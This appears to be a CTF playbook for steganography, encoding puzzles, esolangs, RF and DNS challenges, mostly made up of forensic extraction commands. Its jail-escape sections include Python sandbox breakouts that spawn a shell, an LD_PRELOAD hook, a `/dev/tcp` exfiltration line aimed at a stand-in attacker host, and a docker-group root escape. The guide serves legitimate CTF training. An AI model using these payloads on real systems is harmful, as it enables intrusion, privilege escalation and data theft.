# Steganography + misc/jail playbook

For "there is data hidden in this file" (image/audio/video/other) and cross-category misc
(encoding puzzles, jails, esolangs, QR/RF/DNS). Identify the carrier, run standard
extractors, escalate to manual analysis. Pull prior art:
`prior-art-query.py --corpus ~/.parvsec/prior-art/ctf-writeups --category forensics --keyword "<stego idea>"`.

## The one-command toolkit (preferred)

`scripts/steg-toolkit.sh` runs the `dominicbreuker/stego-toolkit` Docker image over $PWD:
```bash
scripts/steg-toolkit.sh                    # shell in /data
scripts/steg-toolkit.sh zsteg -a img.png   # one tool
scripts/steg-toolkit.sh check_jpg.sh f.jpg # bundled helper
```
If Docker unavailable: `ensure-tool.py zsteg steghide outguess binwalk exiftool foremost zbarimg sox ffmpeg`.

---

## STEP 0: Triage EVERY file

The extension lies. Always run first:
```bash
python3 {plugin_root}/scripts/ensure-tool.py binwalk exiftool foremost zsteg steghide
file f; exiftool f; binwalk -e f; strings -n6 f | head -40; xxd f | head -20
```
- `exiftool` comment/metadata: base64/coords/equations hide here constantly
- Trailing bytes after EOF (PNG IEND / JPEG FFD9 / PDF %%EOF): carve with `dd` / `foremost`
- Appended ZIP: `unzip`, `zip2john` if encrypted
- File size vs expected: extra data = hidden content

---

## IMAGE stego decision tree

### PNG (lossless): zsteg first
```bash
zsteg -a img.png                           # LSB all planes/channels/orders
```
Also: palette tricks (PLTE red values = ASCII), unused palette entries, stegsolve bitplane browser,
alpha channel, width/height CRC brute-force (modify IHDR height to reveal hidden rows),
APNG (`apngdis` to extract frames), PNG chunk reordering, progressive XOR layers.
Ref: `{external_skills}/ctf-forensics/stego-image.md`, `{external_skills}/ctf-forensics/steganography.md`

### JPEG (lossy): steghide/outguess (LSB does NOT work)
```bash
steghide extract -sf f.jpg                  # empty passphrase
stegseek f.jpg rockyou.txt                  # brute-force (fast)
outguess -r f.jpg out.txt
stegdetect f.jpg                            # detect jphide/outguess/jsteg/F5
```
Also: DQT table LSB (unused tables ID 2,3 carry data in `Image.open().quantization`),
F5 detection (+/-1 vs +/-2 AC coefficient ratio), JPEG slack space (data between scan end and EOI),
steghide passphrase in EXIF metadata, thumbnail extraction.
Ref: `{external_skills}/ctf-forensics/stego-image.md`

### BMP: bitplane extraction
```python
from PIL import Image; import numpy as np
pixels = np.array(Image.open('f.bmp'))
for ch in range(3):
    for bit in range(3):
        plane = ((pixels[:,:,ch] >> bit) & 1) * 255
        Image.fromarray(plane.astype(np.uint8)).save(f'bit_{ch}_{bit}.png')
```
Hidden QR often in bit 1 (not bit 0). Scan each with `zbarimg`.

### Any image
- **Appended data after EOF**: IEND/FFD9, often embedded ZIP
- **Binary border stego**: 1px border pixels encode bits clockwise
- **FFT frequency domain**: `np.fft.fft2(img)`, message in magnitude spectrum
- **RGB parity**: (R+G+B) % 2 renders hidden bitmap
- **Cross-channel multi-bit LSB**: R[0], G[1], B[2] different bits per channel
- **Pixel coordinate chain**: R=data, G/B=next pixel (linked list)
- **Seed-based pixel permutation**: Fisher-Yates with known seed + multi-bitplane QR
- **Autostereogram**: duplicate layer, difference blend, shift ~100px
- **Two-layer byte+line interleaving**: deinterleave even/odd bytes, then scanlines
- **Arnold's Cat Map**: iterate forward map on square image until original reappears
- **Image puzzle reassembly**: edge-match pixel differences, greedy placement

---

## AUDIO stego

### Spectrogram
```bash
sox f.wav -n spectrogram -o spec.png -X 2000 -Y 1000 -z 100 -h
```
Hint: "what you HEAR vs SEE" = spectrogram. Also: Sonic Visualiser, Audacity.

### DTMF (phone tones)
```bash
sox f.wav -t raw -r 22050 -e signed-integer -b 16 -c 1 - | multimon-ng -t raw -a DTMF -
```
Digits -> decimal/octal ASCII. **Custom DTMF**: non-standard frequencies; spectrogram first
to identify custom grid. Ref: `{external_skills}/ctf-forensics/stego-advanced.md`

### Morse: decode by ear/tool. Check audio, LED signals, timing patterns.

### LSB in WAV
```bash
pip install stego-lsb; stegolsb wavsteg -r -i f.wav -o out.bin -n 2 -b 1000
```

### Reversed/slowed audio
```bash
sox f.wav rev.wav reverse                   # reverse
sox f.wav slow.wav speed 0.5               # slow down
```

### SSTV (image over audio)
Decode with `qsstv`. May produce DotCode (not QR). May be red herring; check LSB separately.

### DeepSound
`deepsound2john.py` to extract hash, crack with John, retrieve hidden files from WAV.

### Multi-track differential
Two near-identical audio tracks in MKV. Subtract: `sox -m t0.wav "|sox t1.wav -p vol -1" diff.wav`.
Flag in 5-12 kHz band of difference spectrogram.

### Other audio
Audio FFT notes (frequencies -> note names A-G), metadata octal encoding, waveform binary
(positive=1, negative=0), MIDI note pairs, spectrogram hidden QR, cross-channel multi-bit LSB.
Ref: `{external_skills}/ctf-forensics/stego-advanced.md`

---

## VIDEO stego

### Frame extraction + accumulation
```bash
ffmpeg -i video.mp4 -vsync 0 frames/frame_%04d.png
```
**Accumulation** (per-pixel max): flashing objects trace hidden QR/image when composited.
**Averaging**: hidden content appears when noise averaged across frames. Enhance with histogram eq.
**Multi-stream containers**: `ffprobe` to enumerate; flag in secondary stream, not default.
**AVI frame differential**: XOR consecutive frames for hidden pixel data.
**MJPEG trailing bytes**: extra data after FFD9 in each MJPEG frame.
Ref: `{external_skills}/ctf-forensics/stego-advanced-2.md`

---

## Multi-step stego chains (common)
EXIF -> base64 -> URL -> image -> zsteg -> hint -> carve ZIP after IEND -> crack -> outguess -> flag.
Follow the chain; each stage names the next tool.

---

## Python jail escapes

Ref: `{external_skills}/ctf-misc/pyjails.md`

### Class hierarchy chain (most common)
```python
''.__class__.__mro__[1].__subclasses__()
# Find os._wrap_close or subprocess.Popen index
# subclasses[N].__init__.__globals__['system']('cat /flag')
```

### breakpoint() -> pdb shell
```python
breakpoint()   # in pdb: import os; os.system('sh')
```

### __builtins__ via __globals__
```python
().__class__.__bases__[0].__subclasses__()[N].__init__.__globals__['__builtins__']['__import__']('os').system('sh')
```

### Format string injection
```python
"{0.__class__.__mro__[1].__subclasses__()}".format('')
```

### Restricted character workarounds
- `chr()` building: `exec(chr(105)+chr(109)+chr(112)+chr(111)+chr(114)+chr(116))`
- `join`: `open(''.join(['fl','ag','.txt'])).read()` when `+` blocked
- Hex escapes: `'\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f'`
- Unicode: `ｅｖａｌ = eval` (fullwidth)
- Walrus: `(abcdef := "all_letters_now_allowed")`
- Magic comment: `# -*- coding: raw_unicode_escape -*-`
- eval() tuple injection: inject `,` to create tuple with payload

### f-string config injection
Store payload as config value, create key named `eval(stored_key)`. F-string rendering
evaluates key name expression -> RCE.

### Decorator-based escape (no call, no quotes, no `=`)
`@expr` on `def name(): body` compiles to `name = expr(func)` without `ast.Call`.
Chain: `__loader__.load_module.__func__.__globals__["__builtins__"]` for real builtins.

### Other techniques
- **Quine context detection**: globals gate separates validation from payload execution
- **Repunit decomposition**: target as sum of 1, 11, 111... using only `1` and `+`
- **Oracle/Mastermind pattern**: L()=length, Q(i,x)=compare, S(guess)=submit. Binary search
- **Name mangling**: `_ClassName__attr` bypasses `__` prefix blocking
- **Env vars**: PYTHONWARNINGS+BROWSER, PYTHONSTARTUP, PYTHONPATH for RCE

---

## Bash jail escapes

Ref: `{external_skills}/ctf-misc/bashjails.md`

### Identification
Probe each printable char (silent rejection = filtered). Trailing `\` in double-quoted eval
causes "unexpected EOF" (reveals eval context type).

### HISTFILE file read
```bash
HISTFILE=/flag /bin/bash && history
```

### bash -v verbose mode
```bash
bash -v flag.txt                            # prints each line
```

### Wildcards/globbing
```bash
/???/??t /???g                              # /bin/cat /flag
```

### $() substitution
```bash
$(cat /flag)                                # error reveals content
```

### Octal ($'...' ANSI-C quoting)
```bash
$'\143\141\164' $'\057\146\154\141\147'     # cat /flag
```
When only `#$\` allowed: `\$$#` in double-quoted eval -> `$0` -> `bash`.

### LD_PRELOAD hook
```bash
gcc -shared -fPIC -o /tmp/h.so -xc - <<< '__attribute__((constructor)) void i(){system("cat /flag");}'
LD_PRELOAD=/tmp/h.so cat
```

### /dev/tcp exfiltration
```bash
cat /flag > /dev/tcp/attacker/8081          # no netcat needed
```

### GTFOBins thinking
SUID: `find / -perm -4000 2>/dev/null`. Any of xxd/vim/less/python3/perl/awk can read files.
Docker group = root: `docker run -v /:/mnt --rm -it alpine chroot /mnt sh`.

### Post-shell: SUID -> capabilities -> `/proc/*/cmdline` for internal services -> `/dev/tcp`

---

## Encoding puzzles

Ref: `{external_skills}/ctf-misc/encodings.md`, `{external_skills}/ctf-misc/encodings-advanced.md`

### Identification
| Charset | Encoding |
|---|---|
| `A-Za-z0-9+/=` | Base64 |
| `A-Z2-7=` | Base32 |
| `0-9a-fA-F` (even length) | Hex (decode hex FIRST, not base64) |
| No 0/I/O/l | Base58 |

```bash
echo str | base64 -d; echo str | base32 -d; echo hex | xxd -r -p
echo rot | tr 'A-Za-z' 'N-ZA-Mn-za-m'     # ROT13
```

### Caesar brute force
```python
for s in range(26):
    print(s, ''.join(chr((ord(c)-65-s)%26+65) if c.isupper() else chr((ord(c)-97-s)%26+97) if c.islower() else c for c in text))
```

### XOR brute force
```python
for k in range(256):
    r = bytes(b^k for b in data)
    if b'flag' in r: print(k, r)
```

### Multi-layer auto-decode
Priority: all-hex -> hex first (not base64). Ignore troll/decoy flags.

### Advanced encodings
BCD (nibble=digit, 1.5:1 ratio), IEEE 754 float (`struct.pack('>f',v)` = 4 ASCII bytes),
UTF-16 endianness (CJK mojibake), Gray code (`n ^ (n>>1)`), SMS PDU (UDH reassembly),
Verilog/HDL, Morse, Unicode Tags (U+E0000: `chr(ord(ch)-0xE0000)`), Variation Selectors
(U+E0100: `chr((ord(c)-0xE0100)+16)`), keyboard shift cipher, Pigpen, ASCII in numeric
columns (`chr(int(val))`), TOPKEK (`KEK=0 TOP=1 !=repeat`), ROT18 (ROT13+ROT5).

---

## QR codes

```bash
zbarimg qr.png; zbarimg -S*.enable qr.png  # all barcode types
```
**Fragment reassembly**: structural (finder patterns, timing, alignment to place known chunks,
backtrack the rest) or indexed (directory names = base64-encoded indices, sort + stitch).
**Repair**: paste 7x7 finder patterns at 3 corners. Version = `(v*4)+17` modules per side.
**MaxiCode**: hexagonal bullseye, decode with `zxing`. **DotCode**: Aspose online reader.
Ref: `{external_skills}/ctf-misc/encodings.md`

---

## Esoteric languages

| Language | Pattern | Run |
|---|---|---|
| Brainfuck | `++++[>++<-]>.` | bf interpreter |
| Whitespace | S/T/L only (spaces/tabs/newlines) | Stack VM: PUSH + OUTPUT |
| Piet | Color-block image | `npiet img.png` |
| Malbolge | Extremely obfuscated | Malbolge interpreter |
| Custom BF | Themed word substitution | Map words to BF ops by frequency |

**base65536**: CJK unicode = binary. `pip install base65536`.
**Multi-layer chains**: Piet -> base64 -> Malbolge -> flag.
Ref: `{external_skills}/ctf-misc/encodings.md`

---

## RF/SDR signal processing

Ref: `{external_skills}/ctf-misc/rf-sdr.md`

**IQ formats**: cf32 = `np.complex64`, cs16 = `int16.reshape(-1,2)`, cu8 = RTL-SDR raw.
Pipeline: load -> FFT spectrum -> find symbol rate (cyclostationary) -> baseband shift -> LPF -> demod.
**QAM-16**: decision-directed carrier recovery + Mueller-Muller timing. 4-fold ambiguity (0/90/180/270).
Circles = freq offset, spirals = drift, blobs = correct sync.

---

## DNS exploitation

Ref: `{external_skills}/ctf-misc/dns.md`

- **ECS spoofing**: `dig @srv domain TXT +subnet=10.13.37.1/24` (try leet subnets)
- **NSEC walking**: follow NSEC chain to enumerate DNSSEC zone
- **IXFR**: `dig @srv domain IXFR=0` when AXFR blocked; deleted TXT records in diff
- **DNS rebinding**: low-TTL alternating resolution bypasses same-origin
- **DNS tunneling**: data in subdomain queries or TXT responses

---

## Z3 constraint solving

```python
from z3 import *
flag = [BitVec(f'f{i}', 8) for i in range(N)]
s = Solver()
# Add constraints, check sat, extract model
```
Boolean gate network SAT: model each gate as Z3 constraint, solves in ms.
Ref: `{external_skills}/ctf-misc/games-and-vms.md`

---

## Discipline

1. Triage every file (`file`/`exiftool`/`binwalk`/`strings`/`xxd`) before specific tools
2. PNG: zsteg. JPEG: steghide/stegseek. Never LSB on JPEG
3. Follow multi-step chains to the end
4. When stuck: reverse audio, other bitplanes, spectrogram, FFT, frame accumulation
5. `ctf-learn record-lesson --category forensics`
